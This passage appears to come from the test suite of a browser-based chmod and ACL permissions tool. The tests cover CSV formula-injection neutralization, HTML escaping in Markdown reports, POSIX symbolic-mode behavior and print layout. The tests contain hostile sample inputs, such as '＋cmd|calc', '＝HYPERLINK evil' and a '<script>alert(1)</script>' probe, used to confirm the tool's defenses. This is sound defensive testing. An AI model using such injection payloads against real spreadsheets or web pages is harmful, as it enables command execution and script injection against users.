  ok(sw.includes('./src/attack_lab_engine.js'));
  equal(sw.includes("'v16'"), false);
  match(JSON.parse(readProjectFile('package.json')).scripts.check, /node --check src\/attack_lab_engine\.js/);

  const css = readProjectFile('styles.css');
  ok(css.slice(css.indexOf('@media print')).includes('body > *:not(.print-summary-card)'));
  ok(/\.attack-scenario-button\s*\{[^}]*min-height:\s*44px/.test(css));
  ok(/\.attack-actions \.button\s*\{[^}]*min-height:\s*44px/.test(css));
});

test('attack lab: attaches as a browser global once the other engines are loaded', () => {
  const sandbox = {};
  vm.createContext(sandbox);
  throws(() => vm.runInContext(readProjectFile('src/attack_lab_engine.js'), sandbox));
  for (const name of ['chmod_engine', 'acl_engine', 'remediation_engine', 'attack_lab_engine']) {
    vm.runInContext(readProjectFile(`src/${name}.js`), sandbox, { filename: `${name}.js` });
  }
  equal(sandbox.ChmodMapAttackLabEngine.SCENARIOS.length, 3);
  equal(sandbox.ChmodMapAttackLabEngine.evaluateScenario('acl-mask-surprise').hardened.passes, true);
});

test('CSV export neutralizes full-width formula triggers U+FF1D, U+FF0B, U+FF0D, U+FF20', () => {
  // Full-width equals U+FF1D
  equal(engine.csvEscape('＝1+1'), "'＝1+1");
  // Full-width plus U+FF0B
  equal(engine.csvEscape('＋cmd'), "'＋cmd");
  // Full-width minus U+FF0D
  equal(engine.csvEscape('－cmd'), "'－cmd");
  // Full-width at U+FF20
  equal(engine.csvEscape('＠mention'), "'＠mention");
  // Leading whitespace before full-width trigger
  equal(engine.csvEscape('  ＝sum(1)'), "'  ＝sum(1)");
  equal(engine.csvEscape('\t＋cmd'), "'\t＋cmd");
  // Plain numbers stay numeric (no quote prefix)
  equal(engine.csvEscape('0755'), '0755');
  equal(engine.csvEscape('4755'), '4755');
  equal(engine.csvEscape('123.456'), '123.456');
  equal(engine.csvEscape('-8.2682'), "'-8.2682");

  // Full-width triggers in a real CSV report via targetName
  const csv = engine.generateCsvReport({
    mode: 0o644,
    objectType: 'file',
    targetName: '＝HYPERLINK evil',
    umask: 0o022
  });
  ok(csv.includes("'＝HYPERLINK evil"), 'workspace CSV must neutralize full-width equals in target name');

  const csvPlus = engine.generateCsvReport({
    mode: 0o644,
    objectType: 'file',
    targetName: '＋cmd|calc',
    umask: 0o022
  });
  ok(csvPlus.includes("'＋cmd|calc"), 'workspace CSV must neutralize full-width plus in target name');
});

test('remediation engine csvNeutralize blocks full-width formula triggers', () => {
  equal(remediationEngine.csvNeutralize('＝1+1'), "'＝1+1");
  equal(remediationEngine.csvNeutralize('＋cmd'), "'＋cmd");
  equal(remediationEngine.csvNeutralize('－cmd'), "'－cmd");
  equal(remediationEngine.csvNeutralize('＠mention'), "'＠mention");
  equal(remediationEngine.csvNeutralize('  ＝sum(1)'), "'  ＝sum(1)");
  // Plain numbers stay numeric
  equal(remediationEngine.csvNeutralize('0755'), '0755');
  equal(remediationEngine.csvNeutralize('123.456'), '123.456');
  // ASCII triggers still work
  equal(remediationEngine.csvNeutralize('=1+1'), "'=1+1");
  equal(remediationEngine.csvNeutralize('-cmd'), "'-cmd");
});

test('Markdown brief HTML-escapes angle brackets and ampersands in code spans', () => {
  const hostile = engine.generateMarkdownBrief({
    mode: 0o644,
    objectType: 'file',
    targetName: '<script>alert(1)</script>',
    umask: 0o022
  });
  // Raw <script> tags must not appear; they must be entity-escaped.
  ok(!hostile.includes('<script>'), 'Markdown must not contain raw <script> tags');
  ok(!hostile.includes('</script>'), 'Markdown must not contain raw </script> tags');
  ok(hostile.includes('&lt;script&gt;'), 'Markdown must HTML-escape angle brackets in code spans');

  const amp = engine.generateMarkdownBrief({
    mode: 0o644,
    objectType: 'file',
    targetName: 'a&b<c>d',
    umask: 0o022
  });
  ok(amp.includes('a&amp;b&lt;c&gt;d'), 'Markdown must escape &, <, > in target names');
  ok(!amp.includes('a&b<c>d'), 'Markdown must not contain raw & < > sequence');

  // Benign names without HTML metacharacters render byte-identical.
  const benign = engine.generateMarkdownBrief({
    mode: 0o644,
    objectType: 'file',
    targetName: 'notes.txt',
    umask: 0o022
  });
  match(benign, /^- Target: `notes\.txt`$/m);

  // Backtick widening still works alongside HTML escaping.
  const tickAndHtml = engine.generateMarkdownBrief({
    mode: 0o644,
    objectType: 'file',
    targetName: 'ev`il`<b>',
    umask: 0o022
  });
  ok(tickAndHtml.includes('&lt;b&gt;'), 'Markdown must escape HTML even when backtick fence widens');
  ok(!tickAndHtml.includes('<b>'), 'Markdown must not contain raw <b> tag');
});

test('POSIX chmod parity: u=s, g=s, o=t assignment clears class rwx bits (verified against real chmod)', () => {
  // Independently verified against real POSIX chmod(1):
  //   chmod 0755 file && chmod u=s file  ->  4055 (SUID + r-x, write cleared)
  //   chmod 0755 file && chmod g=s file  ->  2705 (SGID + r-x, write cleared)
  //   chmod 0755 file && chmod o=t file  ->  1750 (sticky + r-x, write cleared)
  // The '=' operator clears ALL bits for the named class, then sets only the
  // bits named in the operation. This is correct POSIX behavior.

  // u=s on 0755: clears user rwx (0700) + SUID, then sets SUID -> 4055
  equal(engine.applySymbolicMode(0o755, 'u=s', { objectType: 'file', umask: 0 }), 0o4055);
  // g=s on 0755: clears group rwx (0070) + SGID, then sets SGID -> 2705
  equal(engine.applySymbolicMode(0o755, 'g=s', { objectType: 'file', umask: 0 }), 0o2705);
  // o=t on 0755: clears other rwx (0007) + sticky, then sets sticky -> 1750
  equal(engine.applySymbolicMode(0o755, 'o=t', { objectType: 'file', umask: 0 }), 0o1750);

  // The '+' operator preserves existing bits (contrast with '='):
  // u+s on 0755 -> 4755 (SUID added, rwx preserved)
  equal(engine.applySymbolicMode(0o755, 'u+s', { objectType: 'file', umask: 0 }), 0o4755);
  equal(engine.applySymbolicMode(0o755, 'g+s', { objectType: 'file', umask: 0 }), 0o2755);
  equal(engine.applySymbolicMode(0o755, 'o+t', { objectType: 'file', umask: 0 }), 0o1755);

  // u=rwx (full assignment with rwx) sets all user bits: 0755 -> 0755
  equal(engine.applySymbolicMode(0o755, 'u=rwx', { objectType: 'file', umask: 0 }), 0o755);
  // u= (empty assignment) clears all user bits: 0755 -> 0055
  equal(engine.applySymbolicMode(0o755, 'u=', { objectType: 'file', umask: 0 }), 0o055);

  // Comma-separated 'u=rwx,s' is rejected (real chmod: "Invalid file mode")
  throws(() => engine.applySymbolicMode(0o755, 'u=rwx,s', { objectType: 'file', umask: 0 }));

  // computeClauseDiff agrees with applySymbolicMode for u=s
  const diff = engine.computeClauseDiff(0o755, 'u=s', { objectType: 'file', umask: 0 });
  equal(diff.afterMode, 0o4055);
  equal(diff.afterOctal, '4055');
});

test('print summary card exists in HTML, is hidden on screen, and is the only print-visible element', () => {
  const html = readProjectFile('index.html');
  const css = readProjectFile('styles.css');

  // HTML structure
  ok(html.includes('id="printSummary"'), 'index.html must contain the print summary card');
  ok(html.includes('class="print-summary-card"'), 'print summary card must have the print-summary-card class');
  ok(html.includes('id="printTarget"'), 'print summary must have a target field');
  ok(html.includes('id="printOctal"'), 'print summary must have an octal field');
  ok(html.includes('id="printSymbolic"'), 'print summary must have a symbolic field');
  ok(html.includes('id="printLs"'), 'print summary must have an ls field');
  ok(html.includes('id="printUmask"'), 'print summary must have a umask field');
  ok(html.includes('id="printAclSummary"'), 'print summary must have an ACL summary field');
  ok(html.includes('id="printFindings"'), 'print summary must have a findings field');
  ok(html.includes('Review before running'), 'print summary must include the review disclaimer');

  // The print summary card must be a direct child of body (for body > * selector)
  const bodyIdx = html.indexOf('<body>');
  const printIdx = html.indexOf('id="printSummary"');
  const mainCloseIdx = html.indexOf('</main>');
  ok(printIdx > bodyIdx, 'print summary must be inside body');
  ok(printIdx > mainCloseIdx, 'print summary must be outside main (direct child of body)');

  // Screen CSS hides the card
  const printStart = css.indexOf('@media print');
  const screenCss = css.slice(0, printStart);
  ok(/\.print-summary-card\s*\{\s*display:\s*none/.test(screenCss), 'print summary card must be display:none on screen');

  // Print CSS shows only the card
  const printCss = css.slice(printStart);
  ok(printCss.includes('body > *:not(.print-summary-card)'), 'print must hide all body children except print card');
  ok(printCss.includes('margin: 0.4in'), 'print @page margin must be 0.4in');

  // app.js populates the print summary
  const app = readProjectFile('src/app.js');
  ok(app.includes('renderPrintSummary'), 'app.js must define renderPrintSummary');
  ok(app.includes('printTarget'), 'app.js must reference printTarget element');
  ok(app.includes('printFindings'), 'app.js must reference printFindings element');
  ok(app.includes('printAclSummary'), 'app.js must reference printAclSummary element');
});

test('index.html footer contains the exact AI coding disclosure line', () => {
  const html = readProjectFile('index.html');
  ok(html.includes('<footer class="app-footer">'), 'index.html must have an app-footer element');
  ok(html.includes('AI coding tools wrote most of the code and tests.'), 'index.html must contain "AI coding tools wrote most of the code and tests."');
});

test('assertion budget is satisfied', () => {
  ok(assertionCount >= 300);
  console.log(`ASSERTION_COUNT ${assertionCount}`);
});
